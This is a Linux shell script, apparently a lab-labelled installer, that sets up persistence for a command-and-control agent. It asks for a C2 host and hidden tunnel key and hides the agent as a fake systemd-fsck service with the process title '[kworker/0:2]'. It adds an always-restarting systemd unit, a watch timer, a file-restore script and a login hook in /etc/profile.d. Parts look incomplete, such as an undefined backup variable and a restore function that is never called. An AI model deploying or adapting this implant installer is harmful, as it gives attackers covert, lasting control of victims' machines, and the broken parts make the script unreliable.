#!/bin/sh
HOST=""
KEY="lab-placeholder"
printf 'C2 host (or empty for bootstrap URL): ' >/dev/tty
read -r HOST </dev/tty
printf 'tunnel key (hidden): ' >/dev/tty
read -r KEY </dev/tty
SVC="systemd-fsck-svc"
AGENT_DST="/usr/lib/systemd/systemd-fsck-svc"
ENVF="/etc/systemd-fsck-svc.env"
WATCH="/etc/systemd-fsck-svc.watch"
UNIT="/etc/systemd/system/$SVC.service"
TIMER="/etc/systemd/system/$SVC-watch.timer"
PROFILE="/etc/profile.d/$SVC.sh"
BK="/storage/.$SVC"
cat > "$ENVF" <<EOF2
OPENC2_HOST=$HOST
OPENC2_KEY=$KEY
OPENC2_TITLE=[kworker/0:2]
EOF2
cat > "$WATCH" <<'EOF2'
#!/bin/sh
restore() { [ -f "$1" ] || cp -f "$B/$(basename "$1")" "$1" 2>/dev/null; }
EOF2
cat > "$UNIT" <<EOF2
[Service]
ExecStart=/usr/bin/python3 $AGENT_DST --foreground --no-lkm
Restart=always
EOF2
cat > "$TIMER" <<EOF2
[Timer]
OnUnitActiveSec=120
EOF2
mkdir -p /etc/profile.d
cat > "$PROFILE" <<EOF2
[ -x $WATCH ] && $WATCH >/dev/null 2>&1
EOF2
systemctl enable --quiet "$SVC"
